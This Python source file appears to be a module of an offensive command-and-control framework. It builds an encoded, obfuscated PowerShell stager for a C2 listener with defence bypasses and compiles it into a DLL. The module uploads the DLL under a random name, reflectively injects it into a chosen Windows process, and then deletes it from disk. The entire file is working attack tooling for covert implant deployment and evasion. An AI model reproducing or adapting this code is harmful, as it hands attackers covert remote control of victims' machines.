import random
import string

from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        main_menu = context.main_menu
        params = context.params

        def rand_text_alphanumeric(
            size=15, chars=string.ascii_uppercase + string.digits
        ):
            return "".join(random.choice(chars) for _ in range(size))

        # staging options
        fname = rand_text_alphanumeric() + ".dll"
        listener_name = params["Listener"]
        proc_name = params["ProcName"].strip()
        upload_path = params["UploadPath"].strip()
        arch = params["Arch"].strip()
        full_upload_path = upload_path + "\\" + fname
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]

        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        if proc_name == "":
            raise ModuleValidationException("ProcName must be specified.")

        script_end = ""
        if not main_menu.listenersv2.get_active_listener_by_name(listener_name):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException(f"[!] Invalid listener: {listener_name}")

        # generate the PowerShell one-liner with all of the proper options set
        launcher = main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="powershell",
            encode=True,
            obfuscate=launcher_obfuscate,
            obfuscation_command=launcher_obfuscate_command,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
            bypasses=params["Bypasses"],
        )

        if launcher == "":
            raise ModuleValidationException("Error in launcher generation.")

        launcher_code = launcher.split(" ")[-1]

        script_end += f"Invoke-ReflectivePEInjection -PEPath {full_upload_path} -ProcName {proc_name} "
        dll = main_menu.stagergenv2.generate_dll(launcher_code, arch)
        upload_script = main_menu.stagergenv2.generate_upload(dll, full_upload_path)

        # The upload block goes ahead of the call, in script_end, so the
        # module body stays unedited and finish() can use the obfuscation cache.
        script_end = "\r\n" + upload_script + "\r\n" + script_end

        script_end += "\r\n"
        script_end += f"Remove-Item -Path {full_upload_path}"
        script_end += '\r\n"Invoke-ReflectivePEInjection completed."'

        return context.finish(script_end)
